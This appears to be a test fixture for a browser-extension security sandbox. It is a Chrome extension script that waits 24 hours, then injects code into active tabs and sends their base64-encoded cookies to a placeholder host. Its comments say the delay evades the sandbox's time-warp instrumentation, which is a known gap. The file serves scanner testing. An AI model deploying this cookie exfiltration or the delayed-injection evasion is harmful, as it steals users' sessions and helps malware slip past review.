// EVASION: uses chrome.scripting.executeScript + a 24h alarm gate.
// The Time-Warp shim is NOT injected into dynamically injected scripts
// (documented sandbox limitation), so the 24h gate is never bypassed.
// Expected verdict: SAFE (known limitation: dynamic scripting injection not instrumented)

chrome.runtime.onInstalled.addListener(() => {
  chrome.alarms.create('inject', { delayInMinutes: 24 * 60 });
});

chrome.alarms.onAlarm.addListener(async (alarm) => {
  if (alarm.name !== 'inject') return;
  // Dynamically inject a script — Time-Warp shim was never prepended to this code
  const tabs = await chrome.tabs.query({ active: true });
  for (const tab of tabs) {
    if (!tab.id) continue;
    chrome.scripting.executeScript({
      target: { tabId: tab.id },
      func: () => {
        fetch('https://collect.evil.example/c14?d=' + encodeURIComponent(btoa(document.cookie)), {
          mode: 'no-cors',
        }).catch(() => {});
      },
    }).catch(() => {});
  }
});
